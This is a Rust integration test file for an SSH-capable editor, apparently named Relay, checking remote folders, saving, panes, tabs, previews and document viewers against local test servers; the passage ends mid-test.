//! Tests of the whole application, without a window, against real SSH servers.

#[path = "../../relay-core/tests/common/mod.rs"]
mod common;

use crate::app::App;
use crate::keys::Cmd;
use crate::{commands, sidebar, ui};
use common::Server;
use relay_core::engine::Event;
use relay_core::persist::Dirs;
use relay_core::ssh::{Auth, HostProfile};
use relay_core::vault::{Identity, generate_ed25519, parse_key};
use relay_core::{Location, MachineId};
use std::path::Path;
use std::time::{Duration, Instant};

/// A path as Relay writes it on every system.
fn real(p: impl AsRef<Path>) -> std::path::PathBuf { relay_core::path::from_native(&std::fs::canonicalize(p).unwrap()).into() }
fn local(p: &Path) -> Location { Location::local(relay_core::path::from_native(p)) }

fn frame(a: &mut App) { input(a, vec![]); }
/// One frame in which these things happen.
fn input(a: &mut App, events: Vec<egui::Event>) { output(a, events); }
/// The same, and what the window was asked to do.
fn output(a: &mut App, events: Vec<egui::Event>) -> egui::FullOutput {
    let ctx = a.ctx.clone();
    let size = egui::Rect::from_min_size(egui::Pos2::ZERO, egui::vec2(1200.0, 800.0));
    a.logic();
    let mut out = ctx.run_ui(egui::RawInput { screen_rect: Some(size), time: Some(now()), events, ..Default::default() }, |ui| { crate::app::shortcuts(a); ui::show(a, ui) });
    out.textures_delta.clear();
    for c in std::mem::take(&mut a.deferred) { commands::run(a, c); }
    out
}
static START: std::sync::LazyLock<Instant> = std::sync::LazyLock::new(Instant::now);
thread_local! { static STEPS: std::cell::Cell<Option<f64>> = const { std::cell::Cell::new(None) }; }
/// The time of the next frame: the real one, or after `steady` 10 ms more than
/// that of the last one, however slow the computer is.
fn now() -> f64 {
    let Some(t) = STEPS.get() else { return START.elapsed().as_secs_f64() };
    STEPS.set(Some(t + 0.01));
    t
}
fn steady() { STEPS.set(Some(START.elapsed().as_secs_f64())); }
fn later(s: f64) { STEPS.set(STEPS.get().map(|t| t + s)); }
fn press(a: &mut App, key: egui::Key) {
    let e = |pressed| egui::Event::Key { key, physical_key: None, pressed, repeat: false, modifiers: egui::Modifiers::NONE };
    input(a, vec![e(true), e(false)]);
}
#[track_caller]
fn until(a: &mut App, what: &str, f: impl Fn(&App) -> bool) { until_within(a, 15, what, f) }
fn until_within(a: &mut App, seconds: u64, what: &str, f: impl Fn(&App) -> bool) {
    let t = Instant::now();
    while !f(a) {
        assert!(t.elapsed() < Duration::from_secs(seconds), "waiting for {what}; messages {:?}; the explorer shows {:#?}", a.toasts.iter().map(|t| &t.text).collect::<Vec<_>>(), sidebar::outline(a));
        frame(a);
        std::thread::sleep(Duration::from_millis(5));
    }
}
fn shows(a: &App, l: &str) -> bool { sidebar::outline(a).iter().any(|r| r.trim() == l) }

/// Every piece of text in the window.
fn painted(a: &mut App) -> Vec<String> { texts(a).into_iter().map(|t| t.0).collect() }
/// The same, with places.
fn texts(a: &mut App) -> Vec<(String, egui::Rect)> {
    fn collect(s: &egui::Shape, v: &mut Vec<(String, egui::Rect)>) {
        match s { egui::Shape::Text(t) => v.push((t.galley.text().to_owned(), t.visual_bounding_rect())), egui::Shape::Vec(s) => s.iter().for_each(|s| collect(s, v)), _ => {} }
    }
    let mut v = Vec::new();
    for s in output(a, vec![]).shapes { collect(&s.shape, &mut v); }
    v
}

/// Opens the app on settings in `dir`, trusting host keys and with an open vault.
fn start(dir: &Path) -> App {
    let dirs = Dirs::at(&dir.join("relay"));
    let mut a = App::new(egui::Context::default(), dirs, vec![]).unwrap();
    a.trust_all_hosts();
    // On a busy computer the button is not let go of in time for a click.
    a.ctx.options_mut(|o| o.input_options.max_click_duration = f64::MAX);
    let mut v = a.engine.vault.lock().unwrap();
    if v.exists() { v.unlock("m").unwrap(); } else { v.create("m").unwrap(); }
    drop(v);
    a
}
fn add_server(a: &mut App, dir: &Path, name: &str) -> Option<(Server, MachineId)> {
    let key = generate_ed25519("test", None).unwrap();
    let s = Server::new(dir, name, &parse_key(&key, None).unwrap().public_key().to_openssh().unwrap())?;
    a.engine.vault.lock().unwrap().put_identity(Identity { id: name.into(), private_key: Some(key), ..Default::default() }).unwrap();
    a.engine.put_host(HostProfile { id: name.into(), name: name.into(), host: "127.0.0.1".into(), port: s.port, auth: Auth::Identity { id: name.into() }, ..Default::default() }).unwrap();
    Some((s, MachineId(name.into())))
}

#[test]
fn a_new_server_shows_its_home_folder_and_follows_changes() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let Some((s, id)) = add_server(&mut a, d.path(), "alpha") else { return };
    let home = real(s.dir.join("home"));
    std::fs::create_dir_all(home.join("site/css")).unwrap();
    std::fs::create_dir(home.join("empty")).unwrap();
    std::fs::write(home.join("notes.txt"), "hi").unwrap();
    a.join(&id);
    until(&mut a, "the home folder", |a| shows(a, "notes.txt"));
    assert_eq!(sidebar::outline(&a), ["FOLDERS", "alpha", "  home", "    empty", "    site", "    notes.txt"]);

    // Folders load when opened, and not before.
    let at = |p: &str| Location::new(id.clone(), home.join(p).to_str().unwrap());
    assert!(!shows(&a, "css"));
    for p in ["site", "empty"] { a.ws.layout.expanded.insert(at(p)); a.refresh_dir(at(p)); }
    until(&mut a, "subfolders", |a| shows(a, "css") && shows(a, "Empty"));

    // Changes made on the server by others appear without any action.
    std::fs::write(home.join("site/index.html"), "").unwrap();
    std::fs::remove_file(home.join("notes.txt")).unwrap();
    until(&mut a, "outside changes", |a| { a.ctx.request_repaint(); shows(a, "index.html") && !shows(a, "notes.txt") });
    // Including the loss of an open folder.
    std::fs::remove_dir(home.join("empty")).unwrap();
    until(&mut a, "a removed folder", |a| !shows(a, "empty") && !shows(a, "Empty"));
}

#[test]
fn chosen_folders_survive_a_restart_and_several_servers_coexist() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let Some((s, one)) = add_server(&mut a, d.path(), "one") else { return };
    let (t, two) = add_server(&mut a, d.path(), "two").unwrap();
    std::fs::create_dir_all(s.dir.join("srv/app/src")).unwrap();
    std::fs::write(s.dir.join("srv/app/src/main.rs"), "").unwrap();
    std::fs::write(t.dir.join("home/two.txt"), "").unwrap();
    let app = Location::new(one.clone(), real(s.dir.join("srv/app")).to_str().unwrap());
    // A folder chosen before the server is up replaces the home folder.
    a.add_root(app.clone());
    a.ws.layout.expanded.insert(app.join("src"));
    a.join(&one);
    a.join(&two);
    until(&mut a, "both servers", |a| shows(a, "main.rs") && shows(a, "two.txt"));
    let before = sidebar::outline(&a);
    assert_eq!(before.iter().filter(|r| *r == "  home").count(), 1, "{before:?}");
    a.shutdown();
    drop(a);

    let mut a = start(d.path());
    assert!(shows(&a, "app") && shows(&a, "home"), "roots are known before connecting");
    // The restored connections needed the vault, which was still closed.
    a.join(&one);
    a.join(&two);
    until(&mut a, "both servers again", |a| shows(a, "main.rs") && shows(a, "two.txt"));
    assert_eq!(sidebar::outline(&a), before);
}

#[cfg(unix)]
#[test]
fn unreadable_folders_and_failed_connections_explain_themselves() {
    use std::os::unix::fs::PermissionsExt;
    if unsafe { libc::geteuid() } == 0 { return; }
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let Some((mut s, id)) = add_server(&mut a, d.path(), "alpha") else { return };
    let secret = real(s.dir.join("home")).join("secret");
    std::fs::create_dir(&secret).unwrap();
    std::fs::set_permissions(&secret, std::fs::Permissions::from_mode(0o000)).unwrap();
    a.join(&id);
    until(&mut a, "the home folder", |a| shows(a, "secret"));
    let l = Location::new(id.clone(), secret.to_str().unwrap());
    a.ws.layout.expanded.insert(l.clone());
    a.refresh_dir(l);
    until(&mut a, "the reason", |a| shows(a, "You may not read this folder"));

    a.disconnect(&id);
    until(&mut a, "the offline state", |a| shows(a, "Connect"));
    s.stop();
    a.join(&id);
    until(&mut a, "the failure", |a| sidebar::outline(a).iter().any(|r| r.contains("refused")) && shows(a, "Connect"));
}

#[test]
fn a_new_file_on_a_server_is_editable_and_saved_there() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let Some((s, id)) = add_server(&mut a, d.path(), "alpha") else { return };
    let home = real(s.dir.join("home"));
    a.open_arg(&format!("ssh://alpha{}/new.txt", home.display()));
    until(&mut a, "the new document", |a| a.doc_id().is_some() && shows(a, "home"));
    let doc = a.doc_id().unwrap();
    assert!(!a.is_placeholder(doc), "it does not wait for content that will never come");
    a.edit(|b| b.insert("hello\n", relay_core::buffer::Group::Single));
    commands::run(&mut a, Cmd::Save);
    until(&mut a, "the file", |a| !a.docs[&doc].d.dirty() && shows(a, "new.txt"));
    assert_eq!(std::fs::read_to_string(home.join("new.txt")).unwrap(), "hello\n");
    assert_eq!(a.ws.members.iter().map(|m| &m.machine).collect::<Vec<_>>(), [&id]);

    // Deleting a folder closes its tabs, except where text would be lost.
    std::fs::create_dir(home.join("old")).unwrap();
    for n in ["clean", "edited"] {
        std::fs::write(home.join("old").join(n), n).unwrap();
        let l = Location::new(id.clone(), home.join("old").join(n).to_str().unwrap());
        a.open(l.clone());
        until(&mut a, n, |a| a.doc().is_some_and(|d| d.d.location.as_ref() == Some(&l) && !d.d.buffer.is_empty()));
    }
    a.edit(|b| b.insert("more ", relay_core::buffer::Group::Single));
    a.delete_confirmed(Location::new(id.clone(), home.join("old").to_str().unwrap()));
    until(&mut a, "the deletion", |a| a.docs.len() == 2 && a.docs.values().any(|d| d.d.missing));
    assert!(!home.join("old").exists());
    assert_eq!(a.doc().unwrap().d.buffer.text(), "more edited");
}

#[test]
fn panes_nest_close_and_come_back() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    for n in ["a", "b", "c"] { std::fs::write(d.path().join(n), n).unwrap(); }
    let file = |n: &str| local(&d.path().join(n));
    let open = |a: &mut App, n: &str| { let l = file(n); a.open(l.clone()); until(a, n, |a| a.doc().is_some_and(|d| d.d.location.as_ref() == Some(&l))); };
    let names = |a: &App| -> Vec<Vec<String>> { a.split.panes().iter().map(|p| a.panes[*p].tabs.iter().map(|t| a.docs[&t.doc().unwrap()].d.title.clone()).collect()).collect() };
    frame(&mut a);
    open(&mut a, "a");
    commands::run(&mut a, Cmd::SplitDown);
    open(&mut a, "b");
    commands::run(&mut a, Cmd::FocusPrevPane);
    commands::run(&mut a, Cmd::SplitRight);
    open(&mut a, "c");
    // Two above, one below, as in the first request for this feature.
    let (areas, _) = a.split.place(a.pane_area);
    let order: Vec<_> = a.split.panes().into_iter().map(|i| areas[i]).collect();
    assert!(order[0].y == order[1].y && order[1].x > order[0].x && order[2].y > order[0].y);
    assert_eq!(order[2].w, a.pane_area.w);
    assert_eq!(names(&a), [vec!["a"], vec!["a", "c"], vec!["a", "b"]]);
    let split = a.split.clone();
    a.shutdown();
    drop(a);

    let mut a = start(d.path());
    until(&mut a, "documents", |a| a.docs.values().all(|d| !d.d.buffer.is_empty()));
    assert_eq!((names(&a), &a.split), (vec![vec!["a".into()], vec!["a".into(), "c".into()], vec!["a".into(), "b".into()]], &split));
    assert_eq!(a.doc().unwrap().d.title, "c", "the focus is kept too");
    commands::run(&mut a, Cmd::ClosePane);
    assert_eq!(names(&a), [vec!["a", "c"], vec!["a", "b"]], "tabs move to the neighbour");
    frame(&mut a);
    commands::run(&mut a, Cmd::SplitClose);
    assert_eq!((a.panes.len(), names(&a)[0].len()), (1, 3));
    // Closing the last tab of a pane closes the pane.
    commands::run(&mut a, Cmd::SplitRight);
    commands::run(&mut a, Cmd::CloseTab);
    assert_eq!(a.panes.len(), 1);
}

/// The preview's page count, problems and message once it is up to date.
fn previewed(a: &mut App, what: &str) -> (usize, Vec<String>, Option<String>) {
    let tab = a.tab().unwrap().id;
    frame(a);
    until(a, what, |a| a.latex.result(tab).is_some());
    a.latex.result(tab).unwrap()
}
const PAPER: &str = "\\documentclass{article}\n\\begin{document}\n\\input{part}\n\\newpage Second page\n\\end{document}\n";
/// TeX, and what confines it: without that, every document has to be agreed to first.
fn has_tex() -> bool {
    let runs = |p: &str, a: &[&str]| std::process::Command::new(p).args(a).output().is_ok_and(|o| o.status.success());
    let (tex, bwrap) = (runs("pdflatex", &["--version"]), runs("bwrap", &["--unshare-all", "--ro-bind", "/", "/", "true"]));
    if !tex { common::skip("tex"); } else if !bwrap { common::skip("bwrap"); }
    tex && bwrap
}

#[test]
fn latex_previews_follow_the_source() {
    if !has_tex() { return; }
    let d = tempfile::tempdir().unwrap();
    let dir = d.path().join("paper");
    std::fs::create_dir(&dir).unwrap();
    std::fs::write(dir.join("main.tex"), PAPER).unwrap();
    std::fs::write(dir.join("part.tex"), "One\n").unwrap();
    let mut a = start(d.path());
    let part = local(&dir.join("part.tex"));
    a.open(part.clone());
    until(&mut a, "the source", |a| a.doc().is_some_and(|d| !d.d.buffer.is_empty()));
    commands::run(&mut a, Cmd::TogglePreview);
    // The chapter shows the whole document it belongs to.
    assert_eq!(previewed(&mut a, "the first preview"), (2, vec![], None));
    let tab = a.tab().unwrap().id;
    let work = a.latex.folder(tab).unwrap();

    // Typing updates it without saving, and an error keeps the last pages.
    a.edit(|b| b.insert("Zero\\newpage ", relay_core::buffer::Group::Single));
    assert_eq!(previewed(&mut a, "the edited preview"), (3, vec![], None));
    a.edit(|b| b.insert("\\wrong ", relay_core::buffer::Group::Single));
    let (pages, problems, _) = previewed(&mut a, "the error");
    assert_eq!((pages, problems), (3, vec!["Undefined command \\wrong".to_owned()]));
    assert_eq!(std::fs::read_to_string(dir.join("part.tex")).unwrap(), "One\n");
    assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 2, "nothing is left in the project");

    // The preview returns after a restart, and its folder does not stay.
    assert!(Path::new(&work).exists());
    a.shutdown();
    assert!(!Path::new(&work).exists());
    drop(a);
    let mut a = start(d.path());
    until(&mut a, "the restored source", |a| a.doc().is_some_and(|d| !d.d.buffer.is_empty()));
    assert!(a.tab().unwrap().preview);
    previewed(&mut a, "the restored preview");
    let work = a.latex.folder(a.tab().unwrap().id).unwrap();
    commands::run(&mut a, Cmd::TogglePreview);
    until(&mut a, "the cleanup", |_| !Path::new(&work).exists());
}

#[test]
fn remote_latex_previews_survive_a_lost_connection() {
    if !has_tex() { return; }
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let Some((s, id)) = add_server(&mut a, d.path(), "alpha") else { return };
    let home = real(s.dir.join("home"));
    std::fs::write(home.join("main.tex"), PAPER).unwrap();
    std::fs::write(home.join("part.tex"), "One\n").unwrap();
    a.join(&id);
    until(&mut a, "the server", |a| shows(a, "main.tex"));
    a.open(Location::new(id.clone(), home.join("main.tex").to_str().unwrap()));
    until(&mut a, "the source", |a| a.doc().is_some_and(|d| !d.d.buffer.is_empty()));
    commands::run(&mut a, Cmd::TogglePreview);
    assert_eq!(previewed(&mut a, "the remote preview"), (2, vec![], None));
    let tab = a.tab().unwrap().id;
    a.disconnect(&id);
    until(&mut a, "the offline state", |a| shows(a, "Connect"));
    for _ in 0..5 { frame(&mut a); }
    a.edit(|b| b.insert("% note\n", relay_core::buffer::Group::Single));
    a.join(&id);
    until(&mut a, "the preview after reconnecting", |a| a.engine.state(&id).online() && a.latex.result(tab).is_some_and(|r| r.0 == 2 && r.2.is_none()));
    a.shutdown();
}

#[test]
fn a_restored_remote_preview_waits_for_its_content() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let Some((s, id)) = add_server(&mut a, d.path(), "alpha") else { return };
    let home = real(s.dir.join("home"));
    std::fs::write(home.join("tall.html"), "<div style='height:3000px'>tall</div>").unwrap();
    a.join(&id);
    until(&mut a, "the server", |a| shows(a, "tall.html"));
    a.open(Location::new(id.clone(), home.join("tall.html").to_str().unwrap()));
    until(&mut a, "the source", |a| a.doc().is_some_and(|d| !d.d.buffer.is_empty()));
    commands::run(&mut a, Cmd::TogglePreview);
    a.shutdown();
    drop(a);

    let mut a = start(d.path());
    let tab = a.tab().unwrap().id;
    for _ in 0..5 { frame(&mut a); }
    assert!(a.previews.height(tab).is_none() && !a.previews.web.contains_key(&tab));
    a.join(&id);
    until(&mut a, "the preview", |a| a.previews.height(tab).is_some_and(|h| h >= 3000.0) || a.previews.web.get(&tab).is_some_and(|w| w.pixels.is_some()));
    a.shutdown();
}

#[test]
fn lists_open_at_the_top() {
    use egui::{Event, Key};
    let d = tempfile::tempdir().unwrap();
    let files = d.path().join("files");
    std::fs::create_dir(&files).unwrap();
    for i in 0..60 { std::fs::write(files.join(format!("file{i:02}.txt")), "").unwrap(); }
    let mut a = start(d.path());
    let root = local(&files);
    a.add_root(root.clone());
    for c in [Cmd::QuickOpen, Cmd::CommandPalette] {
        commands::run(&mut a, c);
        until(&mut a, "the list", |a| a.palette.as_ref().is_some_and(|p| p.count() >= 60));
        let offset = |a: &App| a.palette.as_ref().unwrap().offset;
        assert_eq!(offset(&a), 0.0);
        for _ in 0..40 { press(&mut a, Key::ArrowDown); }
        assert!(offset(&a) > 300.0);
        // A new query starts at its best match.
        frame(&mut a);
        input(&mut a, vec![Event::Text("f".into())]);
        until(&mut a, "the query", |a| a.palette.as_ref().unwrap().query() == "f");
        assert_eq!(offset(&a), 0.0);
        for _ in 0..40 { press(&mut a, Key::ArrowDown); }
        assert!(offset(&a) > 0.0);
        press(&mut a, Key::Escape);
        assert!(a.palette.is_none());
        commands::run(&mut a, c);
        for _ in 0..3 { frame(&mut a); }
        assert_eq!(offset(&a), 0.0, "{c:?} opens at the top again");
        press(&mut a, Key::Escape);
    }
}

impl App {
    /// Answers host key questions as a trusting user would.
    fn trust_all_hosts(&mut self) { self.on_ask = Some(Box::new(|e| if let Event::Ask { reply, .. } = e { let _ = reply.send(Some(vec![])); })); }
}

fn titles(a: &App, pane: usize) -> Vec<String> {
    a.panes[pane].tabs.iter().map(|t| match &t.kind {
        crate::app::TabKind::Doc(d) => format!("{}{}", a.docs[d].d.title, if t.temporary { "~" } else { "" }),
        _ => "?".into(),
    }).collect()
}
fn files(dir: &Path, names: &[&str]) -> Vec<Location> {
    std::fs::create_dir_all(dir).unwrap();
    names.iter().map(|n| { std::fs::write(dir.join(n), format!("text of {n}\n")).unwrap(); local(&dir.join(n)) }).collect()
}

#[test]
fn temporary_tabs_are_replaced_until_they_matter() {
    use crate::app::How;
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let f = files(&d.path().join("p"), &["a", "b", "c", "d", "e"]);
    let look = |a: &mut App, l: &Location| { a.open_with(l.clone(), How { temporary: true, ..Default::default() }); let l = l.clone(); until(a, "the file", move |a| a.doc().is_some_and(|d| d.d.location.as_ref() == Some(&l))); };
    look(&mut a, &f[0]);
    look(&mut a, &f[1]);
    assert_eq!(titles(&a, 0), ["b~"]);
    assert_eq!(a.docs.len(), 1, "the replaced document is closed");
    // Editing keeps it, and so does saving; others then open beside it.
    a.edit(|b| b.insert("x", relay_core::buffer::Group::Typing));
    frame(&mut a);
    assert_eq!(titles(&a, 0), ["b"]);
    look(&mut a, &f[2]);
    commands::run(&mut a, Cmd::Save);
    assert_eq!(titles(&a, 0), ["b", "c"]);
    // A double click, also while the file is still loading.
    look(&mut a, &f[3]);
    a.open(f[3].clone());
    assert_eq!(titles(&a, 0), ["b", "c", "d"]);
    a.open_with(f[4].clone(), How { temporary: true, ..Default::default() });
    a.open(f[4].clone());
    until(&mut a, "e", |a| titles(a, 0).contains(&"e".to_owned()));
    // An edit in the very frame of the next click is not lost.
    look(&mut a, &f[0]);
    a.edit(|b| b.insert("unsaved ", relay_core::buffer::Group::Typing));
    a.open_with(f[1].clone(), How { temporary: true, ..Default::default() });
    assert!(titles(&a, 0).contains(&"b".to_owned()));
    frame(&mut a);
    assert!(titles(&a, 0).contains(&"a".to_owned()));

    // Every pane has its own.
    a.single_pane();
    let g = files(&d.path().join("q"), &["1", "2", "3", "4"]);
    look(&mut a, &g[0]);
    a.go_to_side();
    look(&mut a, &g[1]);
    assert!(titles(&a, 0).contains(&"1~".to_owned()));
    assert_eq!(titles(&a, 1), ["2~"]);
    look(&mut a, &g[2]);
    assert_eq!(titles(&a, 1), ["3~"], "a pane does not close while its tab is replaced");
    assert_eq!(a.panes.len(), 2);
    a.shutdown();
    drop(a);
    let mut a = start(d.path());
    until(&mut a, "the session", |a| a.docs.values().all(|d| !d.d.buffer.is_empty()));
    assert_eq!(titles(&a, 1), ["3~"], "it is still temporary after a restart");
    a.pane = 1;
    look(&mut a, &g[3]);
    assert_eq!(titles(&a, 1), ["4~"]);
}

#[test]
fn only_the_last_file_looked_at_appears() {
    use crate::app::How;
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let f = files(&d.path().join("p"), &["a", "b", "c"]);
    for l in &f { a.open_with(l.clone(), How { temporary: true, ..Default::default() }); }
    until(&mut a, "the last file", |a| !titles(a, 0).is_empty());
    for _ in 0..20 { frame(&mut a); std::thread::sleep(Duration::from_millis(5)); }
    assert_eq!(titles(&a, 0), ["c~"]);
}

#[test]
fn several_files_open_in_order_without_duplicates() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let mut f = files(&d.path().join("p"), &["a", "b", "c"]);
    if let Some((s, id)) = add_server(&mut a, d.path(), "one") {
        std::fs::write(s.dir.join("home/remote"), "far away\n").unwrap();
        a.join(&id);
        until(&mut a, "the server", |a| shows(a, "remote"));
        f.insert(1, Location::new(id, real(s.dir.join("home/remote")).to_str().unwrap()));
        a.open_here(f.clone());
        until(&mut a, "all files", |a| a.panes[0].tabs.len() == 4);
        assert_eq!(titles(&a, 0), ["a", "remote", "b", "c"]);
        a.open_here(f.clone());
        for _ in 0..10 { frame(&mut a); std::thread::sleep(Duration::from_millis(5)); }
        assert_eq!(titles(&a, 0).len(), 4, "no duplicates in the same pane");
        // Another pane gets tabs of its own, for the same documents.
        a.go_to_side();
        a.open_here(f[..2].to_vec());
        until(&mut a, "the other pane", |a| a.panes[1].tabs.len() == 2);
        assert_eq!((titles(&a, 1), a.docs.len(), a.panes[0].tabs.len()), (vec!["a".to_owned(), "remote".into()], 4, 4));
    }
}

/// A document with one line of text per page.
fn pdf(pages: &[&str]) -> Vec<u8> {
    let mut o = vec!["<</Type/Catalog/Pages 2 0 R>>".to_owned(), format!("<</Type/Pages/Kids[{}]/Count {}>>", (0..pages.len()).map(|i| format!("{} 0 R ", 4 + 2 * i)).collect::<String>(), pages.len()), "<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>".into()];
    for (i, t) in pages.iter().enumerate() {
        let s = format!("BT /F1 12 Tf 20 70 Td ({t}) Tj ET");
        o.push(format!("<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 100]/Resources<</Font<</F1 3 0 R>>>>/Contents {} 0 R>>", 5 + 2 * i));
        o.push(format!("<</Length {}>>stream\n{s}\nendstream", s.len()));
    }
    let (mut out, mut at) = (b"%PDF-1.4\n".to_vec(), String::new());
    for (i, o) in o.iter().enumerate() { at += &format!("{:010} 00000 n \n", out.len()); out.extend(format!("{} 0 obj{o}endobj\n", i + 1).bytes()); }
    let x = out.len();
    out.extend(format!("xref\n0 {n}\n0000000000 65535 f \n{at}trailer<</Size {n}/Root 1 0 R>>\nstartxref\n{x}\n%%EOF", n = o.len() + 1).bytes());
    out
}
type Shown = (Option<(usize, usize)>, Option<String>);
fn viewed(a: &App) -> Shown { a.tab().and_then(|t| t.viewer()).map(|v| v.state()).unwrap_or_default() }

#[test]
fn documents_and_pictures_open_in_viewer_tabs_on_every_machine() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let dir = d.path().join("p");
    std::fs::create_dir(&dir).unwrap();
    let here = |n: &str| local(&dir.join(n));
    let names: Vec<String> = (0..40).map(|i| format!("Page {i} needle")).collect();
    std::fs::write(dir.join("book.pdf"), pdf(&names.iter().map(String::as_str).collect::<Vec<_>>())).unwrap();
    a.open(here("book.pdf"));
    until(&mut a, "the document", |a| viewed(a) == (Some((40, 0)), None));
    assert!(a.docs.is_empty(), "it is not opened as text");
    // Search reads the pages that were never shown, too.
    a.tab_mut().unwrap().viewer_mut().unwrap().pages().unwrap().search_for("NEEDLE");
    let pages = |a: &mut App| { let v = a.tab_mut().unwrap().viewer_mut().unwrap().pages().unwrap(); (v.found(), v.drawn_scale()) };
    let t = Instant::now();
    while pages(&mut a).0 < 40 { assert!(t.elapsed() < Duration::from_secs(15)); frame(&mut a); std::thread::sleep(Duration::from_millis(3)); }
    a.tab_mut().unwrap().viewer_mut().unwrap().pages().unwrap().select_page(0);
    assert_eq!(a.tab_mut().unwrap().viewer_mut().unwrap().pages().unwrap().selection().as_deref(), Some("Page 0 needle"));
    // The whole page is visible at first; the zoom commands work on it.
    let fitted = pages(&mut a).1;
    commands::run(&mut a, Cmd::ZoomIn);
    frame(&mut a);
    assert!((pages(&mut a).1 / fitted - 1.2).abs() < 0.01);
    commands::run(&mut a, Cmd::ZoomReset);
    frame(&mut a);
    assert_eq!(pages(&mut a).1, fitted);

    // Splitting shows it twice, moving keeps it, and a new version replaces it.
    commands::run(&mut a, Cmd::SplitRight);
    until(&mut a, "the second view", |a| viewed(a).0 == Some((40, 0)));
    assert_eq!(a.panes.len(), 2);
    commands::run(&mut a, Cmd::ClosePane);
    assert_eq!(a.panes[0].tabs.len(), 1, "the same document is not shown twice in one pane");
    std::fs::write(dir.join("book.pdf"), b"%PDF-1.4 being written").unwrap();
    std::thread::sleep(Duration::from_millis(1100));
    a.check_visible_views();
    until(&mut a, "the damaged version", |a| viewed(a).1.is_some());
    assert_eq!(a.tab_mut().unwrap().viewer_mut().unwrap().pages().unwrap().count(), 40, "the last good version stays");
    std::fs::write(dir.join("book.pdf"), pdf(&["One", "Two"])).unwrap();
    std::thread::sleep(Duration::from_millis(1100));
    a.check_visible_views();
    until(&mut a, "the new version", |a| viewed(a) == (Some((2, 0)), None));

    // Pictures, also without a telling name; anything broken explains itself.
    let mut img = image::RgbaImage::from_pixel(30, 20, image::Rgba([9, 9, 9, 100]));
    img.put_pixel(1, 1, image::Rgba([0; 4]));
    img.save(dir.join("icon.png")).unwrap();
    std::fs::copy(dir.join("icon.png"), dir.join("nameless")).unwrap();
    std::fs::write(dir.join("broken.png"), b"\x89PNG\r\n\x1a\nnothing").unwrap();
    std::fs::write(dir.join("locked.pdf"), include_bytes!("../../relay-preview/testdata/locked.pdf")).unwrap();
    for n in ["icon.png", "nameless"] { a.open(here(n)); until(&mut a, n, |a| a.location() == Some(&here(n)) && viewed(a) == (Some((30, 20)), None)); }
    a.open(here("broken.png"));
    until(&mut a, "the reason", |a| viewed(a).1.is_some_and(|e| e.contains("damaged")));
    a.open(here("locked.pdf"));
    until(&mut a, "the question", |a| viewed(a).1.is_some_and(|e| e.contains("password")));
    a.tab_mut().unwrap().viewer_mut().unwrap().enter("open-me");
    until(&mut a, "the unlocked document", |a| viewed(a) == (Some((1, 0)), None));

    let Some((mut s, id)) = add_server(&mut a, d.path(), "one") else { return };
    let home = real(s.dir.join("home"));
    std::fs::write(home.join("far.pdf"), pdf(&["Far", "away"])).unwrap();
    a.join(&id);
    until(&mut a, "the server", |a| shows(a, "far.pdf"));
    a.open(Location::new(id.clone(), home.join("far.pdf").to_str().unwrap()));
    until(&mut a, "the remote document", |a| viewed(a) == (Some((2, 0)), None));
    s.stop();
    a.disconnect(&id);
    for _ in 0..5 { frame(&mut a); }
    assert_eq!(viewed(&a), (Some((2, 0)), None), "it stays readable without the connection");
    a.shutdown();
    drop(a);
    let mut a = start(d.path());
    assert_eq!(a.location().unwrap().name(), "far.pdf");
    frame(&mut a);
    assert_eq!(viewed(&a), (None, None), "it waits for its server");
    let p = a.panes[0].tabs.iter().position(|t| t.shows(&here("book.pdf"))).unwrap();
    a.panes[0].active = p;
    a.on_tab_shown();
    until(&mut a, "the restored document", |a| viewed(a) == (Some((2, 0)), None));
}

#[test]
fn drawings_are_edited_beside_their_picture() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let f = d.path().join("a.svg");
    std::fs::write(&f, "<svg xmlns='http://www.w3.org/2000/svg' width='20' height='10'><rect width='5' height='5'/></svg>").unwrap();
    a.open(local(&f));
    until(&mut a, "the source", |a| a.doc().is_some());
    commands::run(&mut a, Cmd::TogglePreview);
    let state = |a: &App| { let t = a.tab().unwrap().id; a.previews.svg.get(&t).map(|s| (s.state().0, s.state().1.is_some())) };
    until(&mut a, "the drawing", |a| state(a) == Some((Some(a.doc().unwrap().d.buffer.version), false)));
    let before = state(&a).unwrap().0;
    a.edit(|b| b.insert("<", relay_core::buffer::Group::Typing));
    until(&mut a, "the mistake", |a| state(a) == Some((before, true)));
    a.edit(|b| { b.undo(); });
    until(&mut a, "the drawing again", |a| state(a).is_some_and(|s| !s.1 && s.0 != before));
}

fn pointer(a: &mut App, p: egui::Pos2, down: Option<bool>) {
    let mut e = vec![egui::Event::PointerMoved(p)];
    if let Some(pressed) = down { e.push(egui::Event::PointerButton { pos: p, button: egui::PointerButton::Primary, pressed, modifiers: egui::Modifiers::NONE }); }
    input(a, e);
}
fn tab_rect(a: &App, tab: u64) -> egui::Rect { a.ctx.read_response(egui::Id::unique(("tab", tab))).unwrap().rect }
/// Presses on a tab and moves it so that its middle is over `to`.
fn drag_tab(a: &mut App, tab: u64, to: egui::Pos2) {
    frame(a);
    frame(a);
    let from = tab_rect(a, tab).center();
    pointer(a, from, None);
    pointer(a, from, Some(true));
    for i in 1..=4 { pointer(a, from + (to - from) * (i as f32 / 4.0), None); }
    pointer(a, to, None);
}
fn body(a: &App, pane: usize) -> egui::Rect { let mut r = crate::panes::rect(a.split.place(a.pane_area).0[pane]); r.min.y += ui::TAB_H; r }

#[test]
fn tabs_are_dragged_along_their_bar_and_into_splits() {
    use crate::drag::{Side, Target};
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    a.open_here(files(&d.path().join("p"), &["a", "b", "c", "d"]));
    until(&mut a, "the files", |a| a.panes[0].tabs.len() == 4);
